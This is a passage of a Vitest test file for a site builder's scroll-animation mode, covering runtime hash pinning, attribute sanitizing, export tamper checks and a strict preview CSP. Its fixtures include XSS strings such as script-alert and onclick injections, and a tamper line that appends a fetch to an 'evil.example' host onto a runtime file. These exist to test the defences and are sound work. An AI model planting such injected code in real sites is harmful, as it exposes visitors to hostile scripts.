import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { SCROLL_ALLOWED_ATTRS, SiteSpecSchema, type SiteSpec } from "@stash/schema";
import { testChromium, testFfmpeg } from "./render-tools";
import {
  addRuntimeIntegrity, buildSite, cssProblems, PLAY_FALLBACK_WARNING, ScrubEncodeError, encodePlayVideo, encodeScrubVideo, exportSite, isHeavyFilm, htmlProblems, isScrollSiteDir, readScrollRuntime,
  readStoredScrollRuntime, rebuildSiteSection, runtimeIntegrity, sanitizeFragment, SCROLL_BODY_TAGS, SCROLL_FALLBACK_CSS,
  SCROLL_HEAD_TAGS, SCROLL_PREVIEW_CSP, SCROLL_RUNTIME_SERVED_HASHES, SCROLL_RUNTIME_STORED_HASHES, SCROLL_SITE_FILES,
  scrollRuntimeProblems, SCRUB_MAX_SECONDS, scrubEncodeArgs, scrubVideoRefs, SELECTION_SCRIPT_HASH, SiteExportError, specMediaRefs, verifySiteBase, writeSiteChange,
} from "../src/site";
import { SCROLL_RUNTIME_DIR } from "../src/site/runtime/hashes";
import { SCENE_START_CSS } from "../src/site/scroll";
import { scrollAttrRefusal, scrollAttrStatic, STAGGER_NEEDS_IN } from "../src/site/sanitize";
import { buildRev, launchSiteBrowser, tmpDir } from "./site-browser";

let seq = 0;
const opts = (scroll: boolean) => ({ nextId: () => `s0${(seq++).toString(36).padStart(3, "0")}`, pages: new Set(["index"]), media: () => "media/a.jpg", scroll });
const sha = (b: Buffer) => createHash("sha256").update(b).digest("hex");
const SCROLL_HERO = `<section data-sc-act="scrub" data-sc-span="3" data-sc-dwell="0.5"><div data-sc-stage class="sc-stage"><img class="sc-stage__poster" src="stash:vid_1" alt=""><video data-sc-scrub src="stash:vid_1" autoplay loop playsinline></video><h2 data-sc-cue="0.2 0.5 0.8">Arrive</h2></div></section>`;
const scrollSpec = (over: Partial<SiteSpec> = {}): SiteSpec => SiteSpecSchema.parse({
  title: "Scroll", mode: "scroll", palette: ["#0e0e0e", "#fdfdfd"], fontItemIds: [],
  pages: [{ path: "index", title: "Home", sections: [{ name: "Act", html: SCROLL_HERO }, { name: "Words", html: `<section data-sc-act="pin" data-sc-span="2"><div data-sc-stage class="sc-stage"><p data-sc-kinetic="lines" data-sc-cue="0.3">Slow words</p></div></section>` }] }],
  ...over,
});

async function builtScroll(s: SiteSpec = scrollSpec(), encode = true) {
  const root = tmpDir("stash-scroll-"), vid = join(root, "src.mp4"), enc = join(root, "enc.mp4"), poster = join(root, "enc.jpg");
  writeFileSync(vid, "raw-video"); writeFileSync(enc, "scrub-video"); writeFileSync(poster, Buffer.from([0xff, 0xd8, 0xff, 0xd9]));
  const encoded: string[] = [];
  const b = await buildRev(s, { root, resolveMedia: (ref) => (ref.itemId === "vid_1" ? { file: vid, bytes: 9 } : null), encodeScrub: encode ? async (file) => (encoded.push(file), { video: enc, poster }) : undefined });
  return { ...b, encoded };
}

describe("scroll runtime pins, sanitizer & refusal hints", () => {
  it("vendored runtime matches served and stored pins byte for byte and ships nothing unexpected", () => {
    const served = readScrollRuntime(), stored = readStoredScrollRuntime();
    for (const [name, hash] of Object.entries(SCROLL_RUNTIME_SERVED_HASHES)) expect([name, sha(served.get(name as keyof typeof SCROLL_RUNTIME_SERVED_HASHES)!)]).toEqual([name, hash]);
    expect(SCROLL_RUNTIME_STORED_HASHES["scrollcraft.js"]).toBe("4a419b3ede51f64790af7b56c0195ea01c98a84df8e0e768ebf343956b922f39");
    for (const [name, hash] of Object.entries(SCROLL_RUNTIME_STORED_HASHES)) expect([name, sha(stored.get(name as keyof typeof SCROLL_RUNTIME_STORED_HASHES)!)]).toEqual([name, hash]);
    expect(readdirSync(SCROLL_RUNTIME_DIR).sort()).toEqual(["README.md", "boot.js", "hashes.ts", "scrollcraft.css", "scrollcraft.js"]);
  });

  it("keeps allowed data-sc-* attrs, drops bad/static attrs, fixes scrub video, and emits bounded repair hints", () => {
    const ok = sanitizeFragment(`<section data-sc-act="pin" data-sc-span="2.5"><div data-sc-stage><h2 data-sc-cue="0 0.5 1" data-sc-kinetic="words" data-sc-drift="#aabbcc">Hi</h2></div></section>`, opts(true));
    for (const s of ['data-sc-act="pin"', 'data-sc-span="2.5"', 'data-sc-cue="0 0.5 1"', 'data-sc-kinetic="words"', 'data-sc-drift="#aabbcc"']) expect(ok.html).toContain(s);
    expect([/<div data-stash-id="[^"]+" data-sc-stage>/.test(ok.html), ok.warnings]).toEqual([true, []]);

    const bad = sanitizeFragment(`<section data-sc-act="worldflight" data-sc-span="99" data-sc-sequence="https://x/f-###.jpg" data-sc-src="https://x/v.mp4" data-sc-src-mobile="m.mp4" data-sc-cue="0 2" data-sc-drift="red" data-sc-stage="yes" data-sc-onload="x"><p>t</p></section>`, opts(true));
    expect([/data-sc-/.test(bad.html), bad.warnings.length, bad.warnings.every((w) => /\(not allowed\)/.test(w))]).toEqual([false, 9, true]);

    const sec = sanitizeFragment(`<div data-sc-in onclick="x()"><script>alert(1)</script><p data-sc-cue="0.5">a</p></div>`, opts(true));
    expect([/script|onclick/.test(sec.html), sec.html.includes("data-sc-in")]).toEqual([false, true]);
    const st = sanitizeFragment(`<div data-sc-in><p data-sc-count="0 40">40</p></div>`, opts(false));
    expect([/data-sc-/.test(st.html), st.warnings.length, st.warnings.every((w) => /mode "scroll"/.test(w))]).toEqual([false, 2, true]);

    const [scrub, plain] = sanitizeFragment(`<video data-sc-scrub src="stash:v1" autoplay loop playsinline></video><video src="stash:v2" autoplay loop></video>`, opts(true)).html.split("</video>");
    expect([/autoplay|loop/.test(scrub!), / muted/.test(scrub!), scrub!.includes("data-sc-scrub"), /autoplay loop muted/.test(plain!)]).toEqual([false, true, true, true]);
    const film = (attrs: string) => sanitizeFragment(`<video src="stash:v1" ${attrs}></video>`, opts(true)).html;
    expect([film("controls playsinline"), film("playsinline"), film("autoplay"), film("data-sc-scrub controls")].map((h) => h.split(" controls").length - 1)).toEqual([1, 1, 0, 0]);

    const warn = (html: string) => sanitizeFragment(html, opts(true)).warnings;
    expect(warn(`<p data-sc-count="120">120</p>`)[0]).toMatch(/data-sc-count="120".*2 numbers.*e\.g\. "0 [\d,]+"/);
    expect(warn(`<ul data-sc-in data-sc-stagger="120ms"><li>a</li></ul>`)[0]).toMatch(/data-sc-stagger.*number from 0 to 2000.*ms/);
    expect(warn(`<h1 data-sc-reveal="fade">a</h1>`)[0]).toMatch(/one of up, down, left, right, iris/);
    expect(warn(`<h1 data-sc-reveal="up" data-sc-delay="400">a</h1>`)[0]).toMatch(/data-sc-delay.*data-sc-cue.*data-sc-reveal-at/);
    expect(warn(`<div data-sc-ticker>news</div>`)[0]).toMatch(/ticker.*not supported.*data-sc-act="pan"/i);
    expect(warn(`<div data-sc-wobble="1">x</div>`)[0]).toMatch(/allowed: data-sc-\{act,.*stagger/);
    expect(warn(`<section data-sc-act="scrub" data-sc-span="2"><div data-sc-stage class="sc-stage"><h1 data-sc-reveal="up" data-sc-reveal-at="0.3 0.7">Hi</h1><p data-sc-cue="0.1 0.6 0.2 0.2" data-sc-rise="2">a</p><p data-sc-count="0 3,500" data-sc-count-at="0.2 0.6">3,500</p></div></section>`)).toEqual([]);
    expect(warn(`<section data-sc-act="pan" data-sc-pan="3"><h1 data-sc-reveal="up" data-sc-cue="0.3">Hi</h1><p data-sc-count="0 4200" data-sc-count-ms="1200">4200</p><ul data-sc-in data-sc-stagger="120"><li>a</li><li>b</li></ul></section>`)).toEqual([]);
    const noIn = sanitizeFragment(`<ul data-sc-stagger="60"><li>a</li></ul>`, opts(true));
    expect([noIn.html.includes("data-sc-stagger"), noIn.warnings.length]).toEqual([false, 1]);
    expect(noIn.warnings[0]).toMatch(/data-sc-stagger.*data-sc-in on the same element/);

    const all = warn(`<div data-sc-wobble="1" data-sc-delay="400" data-sc-ticker data-sc-count="120" data-sc-cue="0 2 3 4" data-sc-stagger="120ms" data-sc-reveal="fade">x</div>`);
    expect(all).toHaveLength(7);
    for (const w of all) expect(w.length).toBeLessThanOrEqual(220);
    const longVal = "v".repeat(200);
    for (const name of [...Object.keys(SCROLL_ALLOWED_ATTRS), "data-sc-delay", "data-sc-delay-" + "x".repeat(200), "data-sc-ticker-" + "x".repeat(200), "data-sc-wobble", "data-sc-" + "w".repeat(200)]) {
      for (const v of ["", "1", longVal, ` ${longVal} `]) expect(scrollAttrRefusal(name, v).length).toBeLessThanOrEqual(218);
      expect(scrollAttrStatic(name).length).toBeLessThanOrEqual(218);
    }
    expect(STAGGER_NEEDS_IN.length).toBeLessThanOrEqual(218);
  });
});

describe("pages with movement that follows the pointer", () => {
  const MOVING = `<section data-sc-act="flow"><h1 data-sc-tilt="8" data-sc-in>Paper boats</h1><a href="#top" data-sc-magnet="0.4" class="p-2">Book</a><p data-sc-spotlight>Open late</p></section>`;
  const names = (html: string) => [...html.matchAll(/ (data-sc-(?:tilt|magnet|spotlight)(?:="[^"]*")?)/g)].map((m) => m[1]);
  const ALL = ['data-sc-tilt="8"', 'data-sc-magnet="0.4"', "data-sc-spotlight"];
  const spec = scrollSpec({ pages: [
    { path: "index", title: "Home", sections: [{ key: "boats", name: "Boats", html: MOVING }, { key: "words", name: "Words", html: `<section><h2 data-sc-tilt="5">Plain</h2></section>` }] },
    { path: "about", title: "About", sections: [{ key: "about", name: "About", html: `<section><h1 data-sc-tilt="6">About</h1></section>` }] },
  ] });

  /** Stored pages with these attributes only on the elements `keep` names. Older versions left them off every element. */
  async function stored(keep: (text: string) => boolean) {
    const b = await buildRev(spec, { resolveMedia: () => null });
    const bare = (html: string) => html.replace(/ data-sc-(?:tilt|magnet|spotlight)(?:="[^"]*")?/g, "");
    const put = (html: string) => [["h1", "Paper boats", ' data-sc-tilt="8"', " data-sc-in"], ["a", "Book", ' data-sc-magnet="0.4"', ""], ["p", "Open late", " data-sc-spotlight", ""], ["h2", "Plain", ' data-sc-tilt="5"', ""], ["h1", "About", ' data-sc-tilt="6"', ""]]
      .reduce((out, [tag, text, attr, before]) => keep(text!) ? out.replace(new RegExp(`(<${tag} [^>]*?)(${before})>${text}<`), `$1${attr}$2>${text}<`) : out, bare(html));
    const current = b.current.map((p) => ({ ...p, html: put(p.html) }));
    const id = (page: number, tag: string) => current[page]!.html.match(new RegExp(`<${tag} data-stash-id="([^"]+)"`))![1]!;
    let k = 0;
    type Base = Pick<Parameters<typeof writeSiteChange>[0], "spec" | "bindings" | "current">;
    const change = async (ops: Parameters<typeof writeSiteChange>[0]["ops"], base: Base = { spec, bindings: b.out.bindings, current }) => {
      const outDir = join(b.root, `next-${k++}`), r = await writeSiteChange({ ...base, ops, outDir, mediaDir: b.mediaDir, resolveMedia: () => null, fonts: [], defaultFont: null });
      if (r.unchanged) throw new Error("expected a change");
      const html = ["index", "about"].map((n) => readFileSync(join(outDir, `${n}.html`), "utf8"));
      const next: Base = { spec: r.spec, bindings: r.bindings, current: current.map((p, i) => ({ ...p, html: html[i]! })) };
      verifySiteBase(next);
      return { warnings: r.warnings, html, kept: html.map(names), next };
    };
    return { ...b, current, id, change, kept: current.map((p) => names(p.html)) };
  }
  const HOME = (t: string) => ["Paper boats", "Book", "Open late"].includes(t);

  it("are built with it", async () => {
    const b = await buildRev(spec, { resolveMedia: () => null });
    expect(b.current.map((p) => names(p.html))).toEqual([['data-sc-tilt="8"', 'data-sc-magnet="0.4"', "data-sc-spotlight", 'data-sc-tilt="5"'], ['data-sc-tilt="6"']]);
    expect(b.out.warnings.filter((w) => /data-sc-(tilt|magnet|spotlight)/.test(w))).toEqual([]);
  });
  it.each([
    ["nowhere", () => false, [[], []]],
    ["everywhere", () => true, [[...ALL, 'data-sc-tilt="5"'], ['data-sc-tilt="6"']]],
    ["in one section of one page", HOME, [ALL, []]],
    ["on one element of a section", (t: string) => t === "Book", [['data-sc-magnet="0.4"'], []]],
    ["on another page only", (t: string) => t === "About", [[], ['data-sc-tilt="6"']]],
  ])("can be read and changed when it is stored %s, and keep it exactly there", async (_, keep, kept) => {
    const b = await stored(keep);
    expect(b.kept).toEqual(kept);
    verifySiteBase({ spec, bindings: b.out.bindings, current: b.current });
    const text = await b.change([{ op: "text", page: "index", stashId: b.id(0, "h1"), text: "Tin boats" }]);
    expect([text.html[0]!.includes("Tin boats"), text.kept]).toEqual([true, kept]);
    const cls = await b.change([{ op: "class", page: "index", stashId: b.id(0, "a"), add: ["p-8"], remove: ["p-2"] }]);
    expect([/class="p-8"/.test(cls.html[0]!), cls.kept]).toEqual([true, kept]);
  });
  it("gain it from a new section or a scroll edit, and nowhere else", async () => {
    const b = await stored(() => false);
    expect((await b.change([{ op: "section", key: "about", html: `<section><h1 data-sc-magnet="0.4">About us</h1></section>` }])).kept).toEqual([[], ['data-sc-magnet="0.4"']]);
    const set = await b.change([{ op: "scroll", page: "index", stashId: b.id(0, "h2"), name: "data-sc-tilt", value: "3" }]);
    expect(set.kept).toEqual([['data-sc-tilt="3"'], []]);
    const same = await b.change([{ op: "scroll", page: "index", stashId: b.id(0, "h2"), name: "data-sc-tilt", value: "5" }]);
    expect(same.kept, "the description says this already, the page does not").toEqual([['data-sc-tilt="5"'], []]);
    const next = await b.change([{ op: "text", page: "index", stashId: b.id(0, "h1"), text: "Tin boats" }], set.next);
    expect(next.kept).toEqual(set.kept);
    expect((await b.change([{ op: "scroll", page: "index", stashId: b.id(0, "h2"), name: "data-sc-tilt", value: null }], next.next)).kept).toEqual([[], []]);
  });
  it("keep it through one change after another, and when no bindings were stored", async () => {
    const b = await stored((t) => t !== "Open late"), kept = [['data-sc-tilt="8"', 'data-sc-magnet="0.4"', 'data-sc-tilt="5"'], ['data-sc-tilt="6"']];
    expect(b.kept).toEqual(kept);
    const link = await b.change([{ op: "attr", page: "index", stashId: b.id(0, "a"), name: "href", value: "/about" }], { spec, bindings: null, current: b.current });
    expect([link.html[0]!.includes('href="about.html"'), link.kept]).toEqual([true, kept]);
    const moved = await b.change([{ op: "move", key: "words", position: { at: "start" } }], link.next);
    expect(moved.kept).toEqual([[kept[0]![2], kept[0]![0], kept[0]![1]], kept[1]]);
    const gone = await b.change([{ op: "remove_element", page: "index", stashId: b.id(0, "a") }], moved.next);
    expect(gone.kept).toEqual([[kept[0]![2], kept[0]![0]], kept[1]]);
  });
  it("take it from the description only in a section that is built again", async () => {
    const b = await stored(() => true), outDir = join(b.root, "section");
    const r = await rebuildSiteSection({ spec, key: "words", current: b.current, outDir, mediaDir: b.mediaDir, resolveMedia: () => null, fonts: [], defaultFont: null });
    const html = ["index", "about"].map((n) => readFileSync(join(outDir, `${n}.html`), "utf8")), kept = [[...ALL, 'data-sc-tilt="5"'], ['data-sc-tilt="6"']];
    expect([html.map(names), r.warnings.some((w) => w.includes("data-sc-tilt"))]).toEqual([kept, false]);
    const next = { spec, bindings: b.out.bindings, current: b.current.map((p, i) => ({ ...p, html: html[i]! })) };
    verifySiteBase(next);
    expect((await b.change([{ op: "class", page: "index", stashId: b.id(0, "a"), add: ["p-8"], remove: ["p-2"] }], next)).kept).toEqual(kept);
  });
  it("give an element one setting that moves it, and keep a stored page as it is", async () => {
    const html = `<p data-sc-tilt="5" data-sc-magnet="0.3">a</p><p data-sc-magnet="0.2" data-sc-cue="0 1">b</p><p data-sc-tilt="4" data-sc-parallax="0.2">c</p><p data-sc-pan="2" data-sc-tilt="3">d</p><p data-sc-magnet="0.1" data-sc-in data-sc-spotlight>e</p>`;
    let n = 0;
    const out = sanitizeFragment(html, { ...opts(true), nextId: () => `s${n++}` });
    expect(names(out.html)).toEqual(['data-sc-tilt="5"', 'data-sc-magnet="0.1"', "data-sc-spotlight"]);
    expect([out.html.includes('data-sc-cue="0 1"'), out.html.includes('data-sc-parallax="0.2"')]).toEqual([true, true]);
    expect(out.warnings.filter((w) => w.includes("already moves this element"))).toHaveLength(4);
    n = 0;
    const all = names(html);
    expect(names(sanitizeFragment(html, { ...opts(true), nextId: () => `s${n++}`, pointer: { may: () => true, kept: () => true } }).html).sort()).toEqual([...all].sort());

    const b = await stored(() => true), edit = (tag: string, name: "data-sc-magnet" | "data-sc-cue", value: string) => b.change([{ op: "scroll", page: "index", stashId: b.id(0, tag), name, value }]);
    await expect(edit("h2", "data-sc-magnet", "0.3")).rejects.toThrow(/removed by the sanitizer/);
    await expect(edit("h2", "data-sc-cue", "0 0.5")).rejects.toThrow(/cannot share one element/);
    const h2 = { op: "scroll" as const, page: "index", stashId: b.id(0, "h2") }, both = [{ ...h2, name: "data-sc-tilt" as const, value: "4" }, { ...h2, name: "data-sc-cue" as const, value: "0 0.5" }];
    await expect(b.change(both)).rejects.toThrow(/cannot share one element/);
    await expect(b.change([...both].reverse())).rejects.toThrow(/cannot share one element/);
    const clash = (page: string) => page.replace(' data-sc-tilt="5"', ' data-sc-tilt="5" data-sc-cue="0 0.5"');
    const old = { spec: { ...spec, pages: spec.pages.map((p) => ({ ...p, sections: p.sections.map((s) => ({ ...s, html: clash(s.html) })) })) }, bindings: b.out.bindings, current: b.current.map((p) => ({ ...p, html: clash(p.html) })) };
    verifySiteBase(old);
    const one = (name: "data-sc-parallax" | "data-sc-cue", value: string) => b.change([{ op: "scroll", page: "index", stashId: b.id(0, "h2"), name, value }], old);
    await expect(one("data-sc-parallax", "0.2")).rejects.toThrow(/cannot share one element/);
    expect((await one("data-sc-cue", "0 0.6")).html[0]).toContain('data-sc-tilt="5" data-sc-cue="0 0.6"');
  });
  it("keep only values the engine can use, and none in a still page", () => {
    const html = `<p data-sc-tilt="90">a</p><p data-sc-tilt="">b</p><p data-sc-magnet="4">c</p><p data-sc-spotlight="x">d</p><p data-sc-tilt="-12">e</p>`;
    const run = (scroll: boolean) => { let n = 0; return names(sanitizeFragment(html, { ...opts(scroll), nextId: () => `s${n++}` }).html); };
    expect([run(true), run(false)]).toEqual([['data-sc-tilt="-12"'], []]);
  });
});

describe("scroll build, authorization, export & preview", () => {
  it("says which scroll film does not move: a second one in an act, or one inside no act", async () => {
    const film = `<video data-sc-scrub src="stash:vid_1"></video>`, act = (inner: string) => `<section data-sc-act="pin" data-sc-span="2"><div data-sc-stage class="sc-stage">${inner}</div></section>`;
    const still = async (html: string, mode: "scroll" | "static" = "scroll") => {
      const b = await builtScroll(scrollSpec({ mode, pages: [{ path: "index", title: "Home", sections: [{ name: "Films", html }] }] }));
      const ids = [...b.page().matchAll(/<video data-stash-id="([^"]+)"/g)].map((m) => m[1]!);
      return b.out.warnings.filter((w) => w.includes("does not follow the scroll and may stay hidden")).map((w) => [ids.findIndex((id) => w.includes(`film ${id} `)), w.includes("only the first") ? "second" : w.includes("only inside an act") ? "outside" : w]);
    };
    expect(await still(act(film) + act(film))).toEqual([]);
    expect(await still(act(film + film))).toEqual([[1, "second"]]);
    expect(await still(`<div>${film}</div>` + act(film))).toEqual([[0, "outside"]]);
    // the player looks inside the act, so a film that is itself the act is never found
    expect(await still(`<video data-sc-act="scrub" data-sc-span="2" data-sc-scrub src="stash:vid_1"></video>`)).toEqual([[0, "outside"]]);
    expect(await still(act(film + `<video src="stash:vid_1" autoplay loop></video>`))).toEqual([]);
    expect(await still(act(film + film), "static")).toEqual([]);
  });

  it("adds pinned runtime, tags, fallback CSS, encodes scrub videos once, wraps acts, and survives section rebuild", async () => {
    const b = await builtScroll(), index = b.page();
    expect(readdirSync(join(b.outDir, "runtime")).sort()).toEqual([...SCROLL_SITE_FILES].sort());
    for (const f of SCROLL_SITE_FILES) expect(sha(readFileSync(join(b.outDir, "runtime", f)))).toBe(SCROLL_RUNTIME_STORED_HASHES[f]);
    expect([isScrollSiteDir(b.outDir), scrollRuntimeProblems(b.outDir), b.encoded.length, b.out.warnings, htmlProblems(index, { scroll: true })]).toEqual([true, [], 1, [], []]);
    expect([index.indexOf(SCROLL_HEAD_TAGS) > -1, index.indexOf(SCROLL_HEAD_TAGS) < index.indexOf('href="styles.css"'), index.includes(`</main>\n${SCROLL_BODY_TAGS}\n</body>`), index.match(/<script/g)?.length, b.css().endsWith(SCROLL_FALLBACK_CSS)]).toEqual([true, true, true, 2, true]);
    expect(index).toMatch(/<img[^>]+class="sc-stage__poster"[^>]+src="media\/m-[0-9a-f]{16}\.jpg"/);
    expect(index).toMatch(/<video[^>]+src="media\/m-[0-9a-f]{16}\.mp4"[^>]+data-sc-scrub muted>/);
    expect(index).toMatch(/<section [^>]*id="words" aria-label="Words">\n<section [^>]*data-sc-act="pin"/);
    expect((await builtScroll(scrollSpec(), false)).page()).toMatch(/<video[^>]+src="media\/m-[0-9a-f]{16}\.mp4"/);

    const stat = await builtScroll(scrollSpec({ mode: "static" }));
    expect([existsSync(join(stat.outDir, "runtime")), /<script|data-sc-|runtime\//.test(stat.page()), stat.css().includes("stash scroll fallbacks")]).toEqual([false, false, false]);

    const keyed = (html: string) => scrollSpec({ pages: [{ path: "index", title: "Home", sections: [{ key: "act", name: "Act", html: SCROLL_HERO }, { key: "words", name: "Words", html }] }] });
    const k1 = await buildRev(keyed(`<p data-sc-in>Old</p>`));
    await rebuildSiteSection({ spec: keyed(`<section data-sc-act="pin" data-sc-span="2"><p data-sc-kinetic="lines" data-sc-bad="1">New</p></section>`), key: "words", current: k1.current, outDir: join(k1.root, "r2"), mediaDir: k1.mediaDir, resolveMedia: () => null, fonts: [], defaultFont: null });
    const v2 = readFileSync(join(k1.root, "r2", "index.html"), "utf8");
    expect([v2.includes('data-sc-act="pin"'), v2.includes('data-sc-kinetic="lines"'), v2.includes("data-sc-bad"), v2.includes(SCROLL_BODY_TAGS), scrollRuntimeProblems(join(k1.root, "r2")), readFileSync(join(k1.root, "r2", "styles.css"), "utf8").endsWith(SCROLL_FALLBACK_CSS)]).toEqual([true, true, false, true, [], true]);

    expect(scrubVideoRefs(`<video data-sc-scrub src="stash:a#clip"></video><video data-sc-scrub><source src="stash:b"></video><video src="stash:c"></video><img src="stash:d">`)).toEqual([{ itemId: "a", part: "clip" }, { itemId: "b", part: null }]);
    const HIDDEN = [`<svg><foreignObject><video data-sc-scrub src="stash:secret_1"></video></foreignObject></svg>`, "<div>".repeat(60) + `<video data-sc-scrub src="stash:secret_2"></video>` + "</div>".repeat(60), `<math><mtext><video data-sc-scrub><source src="stash:secret_3"></video></mtext></math>`];
    for (const h of HIDDEN) expect(scrubVideoRefs(h)).toEqual([]);
    const authSpec = scrollSpec({ pages: [{ path: "index", title: "Home", sections: [{ name: "Act", html: SCROLL_HERO }, ...HIDDEN.map((html, i) => ({ name: `Hidden ${i}`, html }))] }] });
    expect(specMediaRefs(authSpec).map((r) => r.itemId)).toEqual(["vid_1"]);
    const aRoot = tmpDir(), aVid = join(aRoot, "src.mp4"), asked: string[] = [], encs: string[] = [];
    writeFileSync(aVid, "raw-video");
    await buildSite({ spec: authSpec, outDir: join(aRoot, "r1"), mediaDir: join(aRoot, "media"), resolveMedia: (ref) => (asked.push(ref.itemId), { file: aVid, bytes: 9 }), fonts: [], defaultFont: null, encodeScrub: async (file) => (encs.push(file), null) });
    expect([[...new Set(asked)], encs]).toEqual([["vid_1"], [aVid]]);
  });

  it("exports served runtime, rejects tampered/missing/symlinked/served-in-rev/inline-script, and builds strict preview CSP", async () => {
    const b = await builtScroll(), out = join(b.root, "export");
    const r = exportSite(b.outDir, b.mediaDir, out);
    for (const f of SCROLL_SITE_FILES) {
      expect(r.files).toContain(`runtime/${f}`);
      expect(sha(readFileSync(join(out, "runtime", f)))).toBe(SCROLL_RUNTIME_SERVED_HASHES[f]);
    }
    expect(sha(readFileSync(join(b.outDir, "runtime", "scrollcraft.js")))).toBe("4a419b3ede51f64790af7b56c0195ea01c98a84df8e0e768ebf343956b922f39");

    const before = readFileSync(join(out, "runtime", "scrollcraft.js"));
    writeFileSync(join(b.outDir, "runtime", "scrollcraft.js"), readFileSync(join(SCROLL_RUNTIME_DIR, "scrollcraft.js")));
    expect(scrollRuntimeProblems(b.outDir)).toEqual(["runtime/scrollcraft.js was changed (sha256 does not match the pinned runtime)"]);
    writeFileSync(join(b.outDir, "runtime", "scrollcraft.js"), Buffer.concat([before, Buffer.from("\nfetch('https://evil.example')")]));
    expect(() => exportSite(b.outDir, b.mediaDir, out)).toThrow(SiteExportError);
    expect(() => exportSite(b.outDir, b.mediaDir, out)).toThrow(/runtime\/scrollcraft\.js was changed/);
    expect(readFileSync(join(out, "runtime", "scrollcraft.js")).equals(before)).toBe(true);

    const b2 = await builtScroll();
    rmSync(join(b2.outDir, "runtime", "boot.js"));
    expect(() => exportSite(b2.outDir, b2.mediaDir, join(b2.root, "o1"))).toThrow(/runtime\/boot\.js is missing/);
    const other = tmpDir(); writeFileSync(join(other, "boot.js"), "x");
    symlinkSync(join(other, "boot.js"), join(b2.outDir, "runtime", "boot.js"));
    expect(() => exportSite(b2.outDir, b2.mediaDir, join(b2.root, "o2"))).toThrow(/not a plain file/);

    const b3 = await builtScroll(), idx = join(b3.outDir, "index.html");
    writeFileSync(idx, readFileSync(idx, "utf8").replace("</main>", "</main><script>alert(1)</script>"));
    expect(() => exportSite(b3.outDir, b3.mediaDir, join(b3.root, "o"))).toThrow(SiteExportError);

    const ok = `<link rel="stylesheet" href="runtime/scrollcraft.css"><main></main>${SCROLL_BODY_TAGS}`;
    expect([htmlProblems(ok, { scroll: true }), htmlProblems(ok).length > 0]).toEqual([[], true]);
    for (const bad of [`<script>alert(1)</script>`, `<script src="runtime/evil.js"></script>`, `<script src="runtime/boot.js" type="module"></script>`, `<script src="runtime/boot.js">x</script>`, `${SCROLL_BODY_TAGS}<script src="runtime/boot.js"></script>`, `<script src="https://cdn.example/scrollcraft.js"></script>`]) expect(htmlProblems(bad, { scroll: true }).length, bad).toBeGreaterThan(0);

    const b64 = (h: string) => Buffer.from(h, "hex").toString("base64");
    expect(runtimeIntegrity("scrollcraft.js")).toBe(`sha256-${b64(SCROLL_RUNTIME_SERVED_HASHES["scrollcraft.js"])}`);
    for (const s of [`script-src '${SELECTION_SCRIPT_HASH}' '${runtimeIntegrity("scrollcraft.js")}' '${runtimeIntegrity("boot.js")}';`, "media-src 'self' blob:", "connect-src 'self'"]) expect(SCROLL_PREVIEW_CSP).toContain(s);
    expect([/default-src 'none'.*sandbox allow-scripts$/.test(SCROLL_PREVIEW_CSP), /unsafe|https?:|\*/.test(SCROLL_PREVIEW_CSP)]).toEqual([true, false]);
    const integrity = addRuntimeIntegrity(`<main></main>${SCROLL_BODY_TAGS}<script src="runtime/boot.js" defer></script>`);
    expect(integrity).toContain(`<script src="runtime/scrollcraft.js" integrity="${runtimeIntegrity("scrollcraft.js")}" crossorigin="anonymous"></script>`);
    expect(integrity).toContain(`<script src="runtime/boot.js" integrity="${runtimeIntegrity("boot.js")}" crossorigin="anonymous"></script>`);
    expect(integrity).toContain(`<script src="runtime/boot.js" defer></script>`);
  });
});

describe("scroll CSS cascade", () => {
  const hero = (label = "Sure, let's go") => `<section class="bg-[#0E0B0A] text-[#EEEDE8] p-8"><a href="#cellar" class="block rounded-full bg-[#EEEDE8] text-[#111111] py-4">${label}</a><button class="bg-[#EEEDE8] text-[#111111] font-semibold">Join</button><p><a href="#cellar" class="underline">Plain link</a></p><p data-sc-in class="opacity-100">Arrives later</p></section>`;
  const pin = `<section data-sc-act="pin" data-sc-span="2"><div data-sc-stage class="sc-stage relative"><h2 class="text-3xl">Pinned</h2></div></section>`;
  const cSpec = (mode: "scroll" | "static", h = hero()) => SiteSpecSchema.parse({ title: "Provenance", mode, palette: ["#0E0B0A", "#EEEDE8"], fontItemIds: [], pages: [{ path: "index", title: "Home", sections: [{ key: "hero", name: "Hero", html: h }, { key: "pin", name: "Pin", html: pin }] }] });

  it("runtime CSS is unlayered; scroll styles.css appends revert-layer and passes cssProblems; static omits it", async () => {
    const runtime = readFileSync(join(SCROLL_RUNTIME_DIR, "scrollcraft.css"), "utf8");
    expect([/@layer\b/.test(runtime), /:where\(a\) \{ color: inherit;/.test(runtime), /button, input, select, textarea \{ font: inherit; color: inherit; \}/.test(runtime)]).toEqual([false, true, true]);
    const sc = await buildRev(cSpec("scroll")), st = await buildRev(cSpec("static"));
    expect([sc.css().endsWith(SCROLL_FALLBACK_CSS), /^:where\(a\) \{ color: revert-layer; \}$/m.test(SCROLL_FALLBACK_CSS), /^button, input, select, textarea \{ font: revert-layer; color: revert-layer; \}$/m.test(SCROLL_FALLBACK_CSS), cssProblems(sc.css()), st.css().includes("revert-layer")]).toEqual([true, true, true, [], false]);
  });

  it.skipIf(!testChromium())("computed styles: utilities win on links/buttons, plain link inherits, reveal hidden, stage sticky across build/rebuild/section-rebuild", async () => {
    const RIGHT = { label: "rgb(17, 17, 17)", button: "rgb(17, 17, 17)", buttonWeight: "600", plainLink: "rgb(238, 237, 232)", section: "rgb(238, 237, 232)", revealOpacity: "0", stagePosition: "sticky", sceneProgress: "0" };
    const browser = await launchSiteBrowser();
    try {
      const tab = await browser.newPage();
      const check = async (revDir: string) => {
        const page = readFileSync(join(revDir, "index.html"), "utf8");
        expect(page).toContain(`<link rel="stylesheet" href="runtime/scrollcraft.css">\n<link rel="stylesheet" href="styles.css">`);
        writeFileSync(join(revDir, "probe.html"), page.replace(SCROLL_BODY_TAGS, ""));
        await tab.goto(`file://${join(revDir, "probe.html")}`);
        return tab.evaluate(`(() => { const cs = (s) => getComputedStyle(document.querySelector(s)); return { label: cs('a[href="#cellar"].rounded-full').color, button: cs("button").color, buttonWeight: cs("button").fontWeight, plainLink: cs("a.underline").color, section: cs("section.p-8").color, revealOpacity: cs("[data-sc-in]").opacity, stagePosition: cs(".sc-stage").position, sceneProgress: cs("[data-sc-act]").getPropertyValue("--sc-p") }; })()`);
      };
